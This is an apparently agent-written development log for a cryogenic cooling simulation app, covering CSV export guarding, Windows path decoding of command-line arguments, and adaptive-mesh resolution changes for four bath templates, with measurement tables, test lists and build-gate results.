- Web gate not run: nothing under `src/`, `validation/`, `scripts/` or the package files changed.

Differences from the task, resolved here:

- The guard lives in `csvField` itself, so the run-record, sweep and transient writers needed no change; `export_tables` stopped passing numbers through it instead.
- The stamp-comma rule in `writeStampLines` goes beyond the task's list; it closes the one stamp path that carries user text (`station`): a piece after a comma that starts with a formula character or a double quote is guarded (the double quote since `bc55625e`).
- `writeProjectFileAtomic` creates the temporary file with mode 0600 on POSIX, so an export the window or `--export-dir` creates or replaces is 0600 (it followed the umask before; a replaced file's mode is not kept). Recorded in the contract; `project_file_io.cpp` is document code and is not changed.
- `sweep_cli.cpp`'s `--dump-sweep-csv` writer still writes directly: it is a headless SI dump, not one of the three export writers the task names. Left for the orchestrator to assign if wanted.
- The CLI error text changed from `cannot open export file '<path>'` and `export write failed for '<path>'` to `export write failed for '<path>': <reason>`; no test pinned it.

Review fixes (`bc55625e`, after the review of `64103868`):

- **Save dialog overwrite.** zenity confirms an overwrite only for the name it returns, so a typed `mydesign` whose `mydesign.json` exists was replaced without a question once the extension was added. `saveFileDialog` (POSIX) now asks `zenity --question --no-markup --title=Save --text=<name> already exists. Replace it?` when `needsReplaceConfirm(returned, finalPath, finalExists)` is true (the name was extended and the extended file exists), and returns nothing on No or when the question is closed. `runZenity` was split so the question's exit status is read (`runZenityRaw`). `file_dialog_test` pins the four decision cases and the question's argv.
- **CLI export paths on Windows.** `parseWindowsCommandLine` gives `--export-dir` in the ANSI code page; the `writeExportFile` helpers of `plate_e2e_cli.cpp` and `cycle_cli.cpp` convert the path to UTF-8 before `writeExportFileAtomic` (second round, `30e2a93f`: through `nativeArgToUtf8` in `export_write`, `MultiByteToWideChar(CP_ACP)` then `WideCharToMultiByte(CP_UTF8)`, both strict; the first round's `std::filesystem::path(path).u8string()` decodes in the C locale with the mingw libstdc++ the app ships with, byte by byte, not in the ANSI code page). A path that does not decode gives the usual "export write failed" message. The messages keep the path as given. `export_write_test` pins that POSIX returns the bytes unchanged. `writeExportBytes` is unchanged: its path comes from the dialog in UTF-8.
- **Quoted stamp piece.** `writeStampLines` also guards a piece after a comma that starts with `"`; `csv_format_test` pins `b,"=X"` -> `# station: b,'"=X"`.
- `docs/export-formats.md`: the 0600 bullet says a replaced file loses its mode, the stamp bullet names the double quote, the save-dialog bullet gives the replace question.

Gates, on `bc55625e`: native `native build OK`, `100% tests passed, 0 tests failed out of 275`, `native ctest gate PASSED (log: .gate-logs/native-ctest-20261124-205755.log)`; wincross `wincross compile check PASSED`. Web gate not run, as above.

Second review round (`30e2a93f`): the explicit `CP_ACP` conversion above, and the `writeStampLines` comment reflowed. Gates, on `30e2a93f`: native `native build OK`, `100% tests passed, 0 tests failed out of 275`, `native ctest gate PASSED (log: .gate-logs/native-ctest-20261124-210322.log)`; wincross `wincross compile check PASSED`. Web gate not run, as above. For the orchestrator: the `--export-dir` existence checks (`checkExportDir` in `plate_e2e_cli.cpp`, the check at the top of `runCycleCommand`) predate the step and still use `std::filesystem::path(opts.exportDir)`, so on Windows a non-ASCII directory in a DBCS code page is rejected there before any write; this step did not change them.

Not verified here: the `_WIN32` branches at run time (the atomic write's `MoveFileExW`, the Win32 dialog, and the `MultiByteToWideChar(CP_ACP)`-to-UTF-8 conversion of a non-ASCII `--export-dir` in `nativeArgToUtf8`, `30e2a93f`); the zenity replace question in a live session; zenity 3.x showing the overwrite prompt (this machine has zenity 4.0.1, whose help says of `--confirm-overwrite` "DEPRECATED; does nothing", and GTK4 always confirms); the menu export of a cancelled transient march in a window; how Excel and LibreOffice display the quoted cells.

### Wave 24, second part, merged (2026-11-24, Linux aarch64)

1B.7 (PR #161), 1B.8 (PR #162) and 1C.7 (PR #163) merged into the integration branch at `bbc68dd5`. Gates on that tree: native `100% tests passed, 0 tests failed out of 275`, `native ctest gate PASSED`; wincross `wincross compile check PASSED`. The web gate was not run: nothing under `src/`, `validation/`, `scripts/` or the package files changed. [F] corrections followed in `76e93926` (the README's button names, two comments, two status rows; no code): the native battery was run again with ctest, 275 of 275, and the cross-compile was not, because the only source changes are comments. With 1D.1b and 1D.7 these close E17-F1 (ruling 50).

### Template resolution investigation (2026-11-24, Linux aarch64)

Run on the integration tree at `9ac8a5b7` for owner decision 2 of ruling 48. Three agents; the third re-ran the fast templates and re-assessed the engine's own levels at full precision. Machine load was 9 to 24 on 20 cores, so the times are upper bounds. The probes and their outputs are kept outside the repository on the build machine.

First run of each template at its defaults:

| Template | Policy | Levels, cells, time | Why the target is unmet | Peak against the finer run |
|---|---|---|---|---|
| `ln2-pot` | Adaptive, 0.25 mm | 4, 4716, 1.7 s | one step of 0.354 K (1 mm to 0.5 mm) | 0.152 K below the finest Adaptive run |
| `dry-ice-pot` | Adaptive, 0.25 mm | 3, 3480, 2.0 s | a reversal of 0.457 mK | 0.109 K below |
| `novec-immersion` | Adaptive, 0.25 mm | 4, 3428, 1.2 s | a reversal of 0.052 mK | 0.053 K below |
| `water-vacuum-bath` | Adaptive, 0.25 mm | 4, 5052, 2.1 s | one step of 0.350 K | 0.146 K below |
| `waterblock` | Adaptive, 0.5 mm | 3, 23670, 28.8 s | steps of 10.63 K and 5.21 K | 0.834 K below Uniform 0.125 mm |
| `thermetery-2hp-404a-14900k` | Adaptive, 0.25 mm | 3, 36262, 20.1 s | request budget reached at 0.5 mm | no converged reference |
| `cold-plate-parallel` | Adaptive, 0.5 mm | 2, 110.7 s | fewer than three levels | 0.892 K below Uniform 0.25 mm |
| `cold-plate-serpentine` | Uniform, 0.5 mm | one solve | no check runs | steps of 0.110 K and 0.089 K over 1, 0.5 and 0.25 mm |

The option ruling 51 builds, emulated: the engine run at a tolerance of 0.1 K with a 0.125 mm floor and 5 passes, its levels assessed at 0.2 K by the engine's function with a tie band of 0.01 of the tolerance, the march taken to stop at the first prefix that meets the target.

| Template | Met at level | Cells | Time | Peak against the finest Adaptive run |
|---|---|---|---|---|
| `ln2-pot` | 5 | 14236 | 6.6 s | +0.012 K |
| `dry-ice-pot` | 3 | 6364 | under 5.8 s | -0.030 K |
| `novec-immersion` | 4 | 5164 | under 3.0 s | -0.069 K |
| `water-vacuum-bath` | 5 | 15496 | 8.6 s | +0.013 K |

Other measurements. Uniform Waterblock at 0.5, 0.25 and 0.125 mm: 364.10, 364.75 and 364.96 K in 0.2, 2.1 and 20.7 s (542,720 solid voxels at 0.25 mm, under the default cap of 600,000); Adaptive is refused at 0.125 mm. Uniform `cold-plate-parallel` at 0.5 mm: 343.93 K in 2.4 s, 0.143 K below 0.25 mm. Uniform `ln2-pot` at 1, 0.5 and 0.25 mm: 86.07, 86.24 and 86.33 K, with a bath level fraction of 0.6456 against 0.5275 for Adaptive. The 404a with marking at 0.1 K reaches the request budget at 1 mm (14,912 cells). A tolerance of 1 K gives `dry-ice-pot` TargetMet with no cell marked and a peak 0.24 K below the reference.

Refuted by the checker: that a band of 0.001 of the tolerance clears `dry-ice-pot` (its reversal needs 0.0023), and that marking at half the tolerance is safe for every template (the 404a).

Not verified: the option was emulated and not built; the Waterblock and `cold-plate-parallel` were not run with a separate marking threshold; whether any peak still moves below a 0.25 mm hot spot; the wall residual of any template but `dry-ice-pot`; anything on Windows.

### 1D.8 — The bath templates meet their resolution target (2026-11-24, Linux aarch64, branch `agent/e17/1d.8-bath-template-resolution`, IN REVIEW)

Built in worktree `/home/jiachengliu/cryo-wt/lane1`, preset `dev-linux-gcc`, from `agent/e17-e18-integration` at `007b3db3`. Code commit `f4653efa`, review-fix commit `fa028dc2`; this entry is the docs-only evidence commit on top. [F] ruling 51 (the decision of ruling 48); task `/home/jiachengliu/cryo-baseline/tasks/w25/1D.8.md`.

What the step built:

- **Tie band.** `assessAdaptiveResolution` (`libs/plate/include/cryo/plate/adaptive_resolution.hpp`): the temperature trend test's noise is `\max(10^{-8},\ 0.01\,T_{tol})` kelvin in place of `\min(10^{-8},\ 10^{-6}\,T_{tol})`. The magnitude test, the three-level rule, the distinct-mesh rule and the wetted-area test with its own band are unchanged.
- **Marking fraction.** `AdaptiveDiscretizationPolicy` (`libs/core/include/cryo/discretization.hpp`) gains `std::optional<double> markingFraction{}`; absent means 1. `validateDiscretization` refuses a value that is not finite, not above 0 or above 1 ("Adaptive markingFraction must be a finite number above 0 and at most 1."). The level loop of `simulateAdaptivePlateImpl` marks a cell when its indicator exceeds `markingFraction.value_or(1.0)*temperatureTolerance`; the assessment call still passes `temperatureTolerance`. The key `markingFraction` inside the adaptive object is read and written only when present (`discretization_json.cpp`), is the sixth member `patchAdaptivePolicy` owns (`plate_document_patch.cpp`, after `temperatureTolerance`), and is printed in the result's `requestedPolicy` by `plate_cli_json.cpp` only when set. The plate undo slice, the document key and `samePlateAuthoring` already carry the whole `DiscretizationSpec` (`CRYO_COPY_PLATE_FIELD(discretization)` and its JSON in `plateSectionToOjson`), so the member joins each with no further code. Plate Lab: a "Marking fraction" number field after "Temperature tolerance" in `controls_panel.cpp`, showing 1 when the key is absent, bounded to 1e-6 to 1, with the hint "Cells are marked for refinement above this fraction of the temperature tolerance."; an edit sets the member and sets `inputChanged`, as the tolerance field does.
- **Templates.** `nativePlateTemplateCreationMethod` (`libs/app/src/app_state.cpp`): `ln2-pot`, `dry-ice-pot`, `novec-immersion` and `water-vacuum-bath`, by preset id, author `minCellSize` 0.000125, `maxRefinementPasses` 5 and `markingFraction` 0.5. Every other template is authored as before.
- **Version.** `AdaptivePlateField::algorithmVersion` is `adaptive-hmm-0.1.2` (`libs/core/include/cryo/adaptive_field.hpp`). The two literals in `run_record_test.cpp` follow. No byte-pinned Adaptive output or golden names the literal (grep of `native/tests`, `validation` and the native test sources), so none changed.

Measurement with the built code (item 6). `native/build/dev-linux-gcc/apps/cryostudio/cryostudio_e16_defaults_test <preset>`, twice per preset at load 13 to 16 on 20 cores. The two runs of each preset are identical apart from `seconds=` (`diff` of the outputs with that field removed). The test now prints the observables and every level at 17 significant digits; the tables round them. "Today" is the first run of the tree before the step (`/home/jiachengliu/cryo-baseline/tmpl-res/defaults.out` and the default runs `memo/run_<preset>_.txt`); "Emulated" is option M of the investigation at the level where it met the target (`memo/dec_<preset>_mark0.1.txt`).

| Template | | Levels | Cells | Time | Resolution | Plate peak | Source mean | Source peak |
|---|---|---|---|---|---|---|---|---|
| `ln2-pot` | today | 4 | 4716 | 1.7 s | unmet: temperature change exceeds requested target | 86.11655 K | 85.68980 K | 86.47268 K |
| | emulated | 5 | 14236 | 6.6 s | met at level 5 | 86.28071 K | 85.65360 K | 86.45877 K |
| | built | 5 | 14236 | 6.49 s, 6.52 s | TargetMet: physical observables meet the inter-level target | 86.280712 K | 85.653599 K | 86.458774 K |
| `dry-ice-pot` | today | 3 | 3480 | 2.0 s | unmet: oscillating | 246.09296 K | 245.79062 K | 246.28527 K |
| | emulated | 3 | 6364 | under 5.8 s | met at level 3 | 246.17170 K | 245.76328 K | 246.26786 K |
| | built | 3 | 6364 | 3.17 s, 3.08 s | TargetMet | 246.171704 K | 245.763284 K | 246.267858 K |
| `novec-immersion` | today | 4 | 3428 | 1.2 s | unmet: oscillating | 335.37267 K | 335.13982 K | 335.55073 K |
| | emulated | 4 | 5164 | under 3.0 s | met at level 4 | 335.35640 K | 335.12085 K | 335.53447 K |
| | built | 4 | 5164 | 1.93 s, 1.92 s | TargetMet | 335.356403 K | 335.120846 K | 335.534465 K |
| `water-vacuum-bath` | today | 4 | 5052 | 2.1 s | unmet: temperature change exceeds requested target | 321.71465 K | 321.25906 K | 322.07077 K |
| | emulated | 5 | 15496 | 8.6 s | met at level 5 | 321.87347 K | 321.21905 K | 322.05154 K |
| | built | 5 | 15496 | 9.02 s, 8.61 s | TargetMet | 321.873474 K | 321.219045 K | 322.051537 K |

Each template has one source, so its source mean and peak are the only per-source values. Built against emulated: the level count, the cells and every observable of every level agree to the 1e-5 K the emulation printed, so the difference is below 1e-5 K, against the stop rule's 0.02 K. No template carries `E16_RESOLUTION_UNMET`; their other warnings are as before (`BATH_OPEN_ATMOSPHERE`; `BATH_SLURRY_UNCERTAINTY`; `COOPER_RANGE` and `BATH_CONDENSER_ASSUMED`; `COOPER_RANGE`, `BATH_SUBAMBIENT_PUMPED` and `BATH_LOWPR_COOPER`). The outer loop converged in 7, 13, 7 and 8 iterations, wall residuals 0.0413, 0.0262, 0.0449 and 0.0398 K, energy defects below 3e-11.

Per level, built (plate peak, source mean, source peak in K; the indicator is the level's largest refinement indicator in K; marked is the cumulative count of refinement requests):

| `ln2-pot` level | Cells | Plate peak | Source mean | Source peak | Indicator | Marked |
|---|---|---|---|---|---|---|
| 1 | 1076 | 85.14828 | 86.13942 | 86.57278 | 1.2647 | 352 |
| 2 | 3540 | 85.75145 | 85.83178 | 86.46370 | 0.9564 | 828 |
| 3 | 7488 | 86.09883 | 85.69800 | 86.45495 | 0.4846 | 1440 |
| 4 | 11772 | 86.28071 | 85.65993 | 86.45877 | 0.2436 | 1792 |
| 5 | 14236 | 86.28071 | 85.65360 | 86.45877 | 0.1221 | 2176 |

| `dry-ice-pot` level | Cells | Plate peak | Source mean | Source peak | Indicator | Marked |
|---|---|---|---|---|---|---|
| 1 | 1569 | 245.96037 | 245.89480 | 246.34499 | 0.5062 | 297 |
| 2 | 3648 | 246.07444 | 245.78988 | 246.26675 | 0.2616 | 537 |
| 3 | 6364 | 246.17170 | 245.76328 | 246.26786 | 0.1320 | 697 |

| `novec-immersion` level | Cells | Plate peak | Source mean | Source peak | Indicator | Marked |
|---|---|---|---|---|---|---|
| 1 | 1076 | 334.89557 | 335.37454 | 335.60782 | 0.6569 | 200 |
| 2 | 2476 | 335.18195 | 335.20137 | 335.53807 | 0.4769 | 352 |
| 3 | 4156 | 335.35626 | 335.13365 | 335.53432 | 0.2424 | 496 |
| 4 | 5164 | 335.35640 | 335.12085 | 335.53447 | 0.1220 | 688 |

| `water-vacuum-bath` level | Cells | Plate peak | Source mean | Source peak | Indicator | Marked |
|---|---|---|---|---|---|---|
| 1 | 1076 | 320.77629 | 321.74535 | 322.20079 | 1.2748 | 408 |
| 2 | 3932 | 321.35211 | 321.40508 | 322.06436 | 0.9558 | 932 |
| 3 | 8216 | 321.69443 | 321.26518 | 322.05056 | 0.4846 | 1620 |
| 4 | 13032 | 321.87348 | 321.22538 | 322.05154 | 0.2436 | 1972 |
| 5 | 15496 | 321.87347 | 321.21905 | 322.05154 | 0.1221 | 2356 |

The other templates (key absent). Waterblock: 3 levels; 668, 4896 and 23670 cells; plate peaks 357.63284, 368.26397 and 364.12405 K; source mean 358.364362 K and peak 365.192424 K; exit rise 2.3923367888969 K (the 1D.4 pin holds); reason "Temperature change exceeds requested target", 28.6 s. `thermetery-2hp-404a-14900k`: 3 levels; 2088, 11230 and 36262 cells; plate peaks 266.63753, 268.47363 and 268.38995 K; source mean 262.200144 K and peak 268.953074 K; request budget reached at 8192 marks; 19.5 s. `cold-plate-parallel` (scratch probe, `AppState::createColdPlate(Parallel)` through `SolverThread`, 109.3 s): 2 levels, 14624 and 53474 cells, plate peaks 342.84120 and 343.18331 K, source mean 338.518079 K and peak 343.753108 K, mixed exit 304.784981 K, request budget reached. Every one of these numbers equals the tree before the step at the precision it was recorded: `defaults.out` (levels, cells, reason, exit rise and duty to 15 digits, wall residual and energy defect to 6) and the investigation's full-precision re-runs of the old code (`memo/run_waterblock_default.txt`, `memo/run_thermetery-2hp-404a-14900k_default.txt`, `measure/def_cp-parallel.txt`: every level's cells, marks, indicator and temperatures to 1e-5 K, the final observables to 1e-6 K). The comparison is at that printed precision, not bit for bit: the integration build was not run for it. With the key absent the code differs from the tree before only in the tie band, which acts on the assessment alone; the assessment changes the field only through the stop after a level that meets the target, and these runs have the same levels, the same final reason and the same last level as before, so the arithmetic they ran is the arithmetic of the tree before.

Why no cell at the hot spot goes below 0.25 mm (item 7). It is the marking threshold, in the line `if(indicator[c]<=markingThreshold)break;` of the level loop (`adaptive_plate.cpp`), together with the rule that a marked cell is halved once per level (`target=std::max(policy.minCellSize,width*.5)`). The hot spot is not where the indicator is. A scratch probe rebuilt the engine's indicator (the jump of the temperature gradient across a same-body face times the cell width) from the published field, and it matches the engine's `maxIndicator` for every level checked. On `ln2-pot` at its last level (pass 5) the hottest cell is a 0.5 mm cell at (19.75, 20.25, 0.25) mm with an indicator of 0.0296 K, and the largest indicator within 1 mm of it is 0.0300 K, against a marking threshold of 0.1 K; the same at level 4. On `water-vacuum-bath` the hottest cell is 0.5 mm, indicator 0.0309 K (0.0313 K within 1 mm). The 2816 cells of 0.25 mm lie in a band 13.5 to 26.5 mm in x and y and 0 to 1 mm in z, around the edge of the 14 to 26 mm source footprint, where the flux has its step. At level 5 the largest indicators by width are 0.1221 K (0.25 mm, 380 cells over the threshold), 0.1189 K (0.5 mm, 4 cells), 0.0972 K (1 mm) and 0.092 K (2 and 4 mm). Those 380 marked 0.25 mm cells would become 0.125 mm on a sixth level, but the run stops at level 5: the target is met and the five passes are spent. On `novec-immersion` (stops at level 4, the target met) the hottest cell is 1 mm, indicator 0.0620 K; on `dry-ice-pot` (stops at level 3) it is 1 mm, indicator 0.0294 K. No limit of the preparation is involved: the floor of pass 5 is 0.125 mm, and the requests are honoured (the 352 cells of 0.5 mm marked at level 4 became the 2816 cells of 0.25 mm at level 5).

Tests, each shown to fail without its change (the change reverted alone in the source, the targets rebuilt, the test run, the source restored; a scratch script `revert_demo.py`):

| Reverted | Test | First failures |
|---|---|---|
| tie band | `plate::adaptive_plate` | "a reversal whose last leg is under 1% of the target meets it" |
| marking threshold | `plate::adaptive_plate` | "markingFraction 0.5 marks the cells above half the tolerance" |
| JSON read and write | `plate::discretization` | "markingFraction is read when present", "is written when present", "round-trips", "markingFraction 1 (the upper bound) is accepted" |
| | `app::app_state` | "the template's authored discretization JSON is exact (markingFraction only on the four bath templates)" for each of the four |
| | `app::document_revision` | "adaptive markingFraction: the case changes the saved bytes exactly when expected" |
| | `cryostudio::plate_cli_json` | "E17 1D.8: canonical input prints a set markingFraction" |
| | `cryostudio::export_stamp` | "markingFraction 0.5 changes the hash", "a set markingFraction, even 1, enters the hash" |
| validation | `plate::discretization` | "a markingFraction outside (0, 1] or not a number is refused on read" |
| patch key | `app::app_state` | "markingFraction is saved beside foreign policy members", "keeps it across reopen, byte-identically", "an edit of another policy member keeps markingFraction" |
| | `app::document_revision` | the row's bytes and `documentDirty()` checks |
| CLI print | `cryostudio::plate_cli_json` | "the result's requestedPolicy prints a set markingFraction" |
| templates | `app::app_state` | the authored-policy check and the exact JSON, per bath template |
| | `cryostudio::e16_defaults` (`ln2-pot`) | "missing actual authored default policy" |
| tie band and marking, templates kept | `cryostudio::e16_defaults`, each of the four | "the first run does not meet the Resolution check (resolution=2, E16_RESOLUTION_UNMET=1)", with the levels printed |

The new cases: in `adaptive_plate_test`, a reversal with its last leg (or its first) under 1% of the target meets it, one with both legs at 1.1% and one with legs of 98% and 2% still oscillate, and the existing case at 0.4 of the tolerance still fails; `markingFractionThreshold` picks the tolerance from the first level's largest indicator, so that the key absent marks nothing, the key at 0.5 marks cells, the same marking at a tolerance of half with the key absent gives the same meshes, marks and indicators, and the result's reason is the assessment against the whole tolerance. The existing `retainedPhysicalTargets` case (key absent) now reads the engine's threshold `markingFraction.value_or(1.0)*temperatureTolerance` (review fix, `fa028dc2`); with its fixture the value is the tolerance, and it passes. `discretization_test`: absent reads and writes as absent with the exact bytes of before, present round-trips, 0, -0.5, just over 1, 2, a string and null are refused on read, and 0, -0.1, 1.5, infinity and NaN are refused by `validateDiscretization`, by the writer and by `simulatePlate`. `app_state_test`: the exact authored discretization JSON of each of the six plate presets; the document patch (a design without the key saves byte-identically, also after a policy edit and its undoing; a design with it keeps it across reopen and another member's edit; removing it erases it). `document_revision_test`: the mutation-family row "adaptive markingFraction". `export_stamp_test`: a default Adaptive request without the key has the pinned run fingerprint `fnv1a64:6aae7a7978028508`, and a set key, 0.5 or 1, changes it. `plate_cli_json_test`: the canonical input and the result's `requestedPolicy` print the key only when set. `e16_defaults_test`: the authored policy per preset (the four 0.125 mm, 5 passes, fraction 0.5; Waterblock 0.5 mm and the 404a 0.25 mm, 4 passes, no fraction) and, for the four, TargetMet with no `E16_RESOLUTION_UNMET`; nothing new is asserted about the Waterblock or the 404a, and the Waterblock exit-rise pin is unchanged.

Gates on code commit `f4653efa`:

- `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane1 native`: "native build OK", "100% tests passed, 0 tests failed out of 275", "Total Test time (real) = 90.86 sec", log `.gate-logs/native-ctest-20261124-214607.log` (`cryostudio::e16_defaults` passed in 69.35 s).
- `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane1`: "wincross compile check PASSED", log `.gate-logs/wincross-20261124-214745.log`.
- The web gate was not run: nothing under `src/`, `validation/`, `scripts/` or the package files changed.

Review fixes, commit `fa028dc2` (records and one test expression; no engine code changed): the release note and the `e16-adaptive-plate.md` amendment no longer say that a design without the key runs exactly as before, because the 1% tie band can meet the target at an earlier level and the march stops there; the interval in `e16-alpha-contracts.md` is a LaTeX code span; the `export_stamp_test` comment says the pre-1D.8 fingerprint holds by construction; `retainedPhysicalTargets` reads the engine's marking threshold. Gates on `fa028dc2`:

- `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane1 native`: "native build OK", "100% tests passed, 0 tests failed out of 275", "Total Test time (real) = 88.53 sec", log `.gate-logs/native-ctest-20261124-215705.log`.
- `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane1`: "wincross compile check PASSED", log `.gate-logs/wincross-20261124-215840.log`.

Recorded, accepted:

- The Plate Lab field's lower bound is 1e-6, not an open bound at 0: the number field clamps to a closed range, and 0 is invalid.
- The member is declared `std::optional<double> markingFraction{}` with a brace initializer. Without one, GCC's `-Wmissing-field-initializers` (an error under `-Werror`) fires on the existing five-value aggregate initializations of the policy in the tests; with it the old initializations compile unchanged and mean what they meant.
- The fingerprint pin was computed by this build. That it is the value of the tree before rests on the canonical input writing the same five members with the key absent (`discretization_test` pins those bytes); it was not computed by the old build.

What this does not establish (ruling 51): no Adaptive run measured, these included, refines the hot spots below 0.25 mm (they stay at 0.5 or 1 mm, above), so the finest Adaptive run is not a converged limit, and the `ln2-pot` Uniform sequence suggests about 0.13 K more below 0.25 mm, an inference. TargetMet here is the empirical inter-level target of E16, not an error bound.

Not verified: nothing ran on Windows (the `_WIN32` side compiled only); nobody looked at the Plate Lab field in a window; the Waterblock, 404a and `cold-plate-parallel` comparisons are at the printed precision of the earlier runs, not bit for bit; an older build opening a design with the key ignores it and marks at the target, as option M said, and this was not run; the web app (frozen) ignores the key and was not run.

### 1C.8 — Headless export paths are decoded once (2026-11-24, branch `agent/e17/1c.8-cli-export-paths`, IN REVIEW)

Built in worktree `/home/jiachengliu/cryo-wt/lane2`, preset `dev-linux-gcc`, from `agent/e17-e18-integration`. Code commit `e21a5f59`; review fixes (message text, line wraps) in `a0440d90`, after which native 275/275 and wincross were run again; the commits after it change only docs.

- Added `cryostudio::exportDirectoryExists(const std::string& arg)` to `export_write.hpp/.cpp`: `nativeArgToUtf8`, then `std::filesystem::is_directory` on a path built from a `std::u8string` (as `writeProjectFileAtomic` does); false when the conversion returns nothing. `checkExportDir` (plate_e2e_cli.cpp) and the top of `runCycleCommand` (cycle_cli.cpp) call it and keep their "is not an existing directory" messages, naming the argument as given.
- `writeCsvFile` (sweep_cli.cpp) converts its path with `nativeArgToUtf8` and writes through `writeExportFileAtomic` (no `std::ofstream`). Bytes and the success path are unchanged. Failure message: `sweep: export write failed for '<path>': <step>` (the step text is new; only a failed `nativeArgToUtf8` conversion prints `sweep: cannot open --dump-sweep-csv '<path>'`; a destination that cannot be created now prints the write-failed message). On Linux the sweep CSV is now created with mode 0600, as every export file is (docs/export-formats.md).
- `cryostudio::export_write` gained cases: existing directory, missing directory, a file, empty argument and (POSIX only, where the argument is bytes and passes through unchanged) a directory with non-ASCII UTF-8 characters, a missing one, and a write into it.
- Commands: `ninja -C native/build/dev-linux-gcc -j 8`; `ctest -R 'export|sweep|plate_e2e|cycle'` gave `100% tests passed, 0 tests failed out of 39`. Gates on the committed tree: `gates.sh ... native` gave `100% tests passed, 0 tests failed out of 275` and `native ctest gate PASSED`; `wincross.sh` gave `wincross compile check PASSED`. Web gate not run: nothing under src/, validation/, scripts/ or the package files changed.
- docs/export-formats.md: the rule sentence now names `--dump-sweep-csv` among the atomic writers.
- Not verified: the `_WIN32` branch only compiles here; decoding a real double-byte `--export-dir` needs a Windows machine.

### 1A.7 — Window startup decodes its path arguments once (2026-11-24, branch `agent/e17/1a.7-open-path-decoding`, IN REVIEW)

Built in worktree `/home/jiachengliu/cryo-wt/lane2`, preset `dev-linux-gcc`, from `agent/e17-e18-integration`. Code commit `fd29e286`; the commit after it changes only docs.

- Added `cryostudio::openStartupDesign(app, session, argPath, error)` (declared in `window_staging.hpp`, defined in `window_staging.cpp`): `nativeArgToUtf8(argPath)`, then `openWindowDesign` with the UTF-8 result. A path that does not decode fails with `cannot open design file: <argPath>`; when the open fails with the "cannot open/read design file: <utf8>" text, the path in it is put back to `<argPath>` as given. `StartupSource::Open` and `loadDesign` (its only callers: `--plate-demo`) both use it. The `open: staged '...'` notice and the `plate-demo: cannot open <path>` marker are unchanged. `openWindowDesign` is unchanged; its declaration in `window_startup.hpp` already says "UTF-8 paths", so no comment was added there.
- Mismatches the audit found and this step fixed: (1) `importStlIntoApp` (plate_import.cpp) called `std::filesystem::file_size(stlPath)` and `std::filesystem::path(stlPath).filename().string()` on the narrow argument; it now decodes once and uses a `std::u8string` path for both, so the mesh name stored in the design is the UTF-8 file name. This serves `--mesh` and `--import-stl` at window startup and in the headless commands. (2) `--save-plate-project` passed the narrow argument to `saveDesignFileAtomic`, which reads UTF-8 (plate_e2e_cli.cpp); it now decodes first. (3) `--check-golden` passed the narrow argument to `cryo::testing::loadJsonFile(std::filesystem::path)` (cycle_cli.cpp); it now decodes first and builds the path from a `std::u8string`. CMake: `export_write.cpp` added to `cryostudio_window_staging_test` and `cryostudio_plate_import_test`.
- Audit of every flag whose operand is a file or directory path. "Narrow" is a CRT or std::ifstream/ofstream/fopen call on the token; it reads the ANSI code page on Windows and agrees with the token.

| Flag | Consumer | How it reads the bytes | Verdict |
|---|---|---|---|
| `--open` (window) | `stageWindowStartup`, `openStartupDesign` (window_staging.cpp) then `openWindowDesign` (window_startup.cpp) | UTF-8 (`std::u8string` path) | Was a mismatch; fixed, decoded by `nativeArgToUtf8` |
| `--plate-demo` (window) | `loadDesign` (window_staging.cpp), same path | UTF-8 | Was a mismatch; fixed the same way |
| `--mesh` (window) | `importStlIntoApp` (plate_import.cpp) | `std::ifstream` narrow; `file_size` and `filename` were `std::filesystem::path(narrow)` | Was a mismatch (size, mesh name); fixed |
| `--open`, `--mesh` (legacy `--dump-field` / `--dump-3d`) | `inputFromDesign` (legacy_plate_cli.cpp, lines 153 and 198) | `std::ifstream` narrow | Agrees; unchanged |
| `--import-stl` (window, `--run-plate`, `--sweep`, transient) | `importStlIntoApp` via window_staging.cpp, plate_e2e_cli.cpp, sweep_cli.cpp, transient_cli.cpp | as `--mesh` | Fixed once in `importStlIntoApp` |
| `--open` (`--run-cycle`, builder layout, `--sweep`) | `loadHeadlessAppSource` (headless_app_source.cpp) | `std::ifstream` narrow | Agrees; unchanged |
| `--open` (`--run-plate` family, `--plate-use-sample` etc.) | plate_e2e_cli.cpp, the design read | `std::ifstream` narrow | Agrees; unchanged |
| `--open` (`--run-transient`, `--open-transient` headless) | transient_cli.cpp, the design read | `std::ifstream` narrow | Agrees; unchanged |
| `--dump-field`, `--dump-3d` | `writeBmp` (legacy_plate_cli.cpp) | `std::fopen` narrow | Agrees; unchanged |
| `--save-roundtrip` in and out | `runSaveRoundTrip` (save_roundtrip_cli.cpp) | `std::ifstream` and `std::ofstream` narrow | Agrees; unchanged |
| `--dump-results-json` | `runCycleCommand` (cycle_cli.cpp) | `std::ofstream` narrow | Agrees; unchanged |
| `--check-golden` | `runCycleCommand`, `cryo::testing::loadJsonFile(std::filesystem::path)` | `std::filesystem::path(narrow)` | Was a mismatch; fixed (decode, `std::u8string` path) |
| `--check-spec` | `runCycleCommand` (cycle_cli.cpp) | `std::ifstream` narrow | Agrees; unchanged |
| `--dump-graph-layout`, `--check-layout` | `runBuilderLayoutDump` (builder_layout_cli.cpp) | `std::ofstream` and `std::ifstream` narrow | Agrees; unchanged |
| `--dump-plate-json` | plate_e2e_cli.cpp | `std::ofstream` narrow | Agrees; unchanged |
| `--dump-plate-loop-json` | plate_e2e_cli.cpp | `std::ofstream` narrow | Agrees; unchanged |
| `--save-plate-project` | plate_e2e_cli.cpp, `saveDesignFileAtomic` then `writeProjectFileAtomic` | UTF-8 (`std::u8string` path) | Was a mismatch; fixed, decodes first |
| `--dump-transient-json` | transient_cli.cpp | `std::ofstream` narrow | Agrees; unchanged |
| `--check-coolant-table` in and out | coolant_table_cli.cpp | `std::ifstream` and `std::ofstream` narrow | Agrees; unchanged |
| `--dump-workshop`, `--ws-e2e-dump` | `writeBinaryFile` (workshop_cli.cpp) | `std::ofstream` narrow | Agrees; unchanged |
| `--check-workshop` | workshop_cli.cpp | `std::ifstream` narrow | Agrees; unchanged |
| `--ws-image` | `writeBmpLocal` (workshop_cli.cpp) | `std::ofstream` narrow | Agrees; unchanged |
| `--check-route-spec` | `workshop::checkRouteSpec` (workshop_cli.cpp) | `std::ifstream` narrow | Agrees; unchanged |
| `--export-dir` | `exportDirectoryExists`, `writeExportFile` (export_write.cpp, cycle_cli.cpp, plate_e2e_cli.cpp) | decoded once with `nativeArgToUtf8` (1C.8), then UTF-8 | Confirmed: agrees |
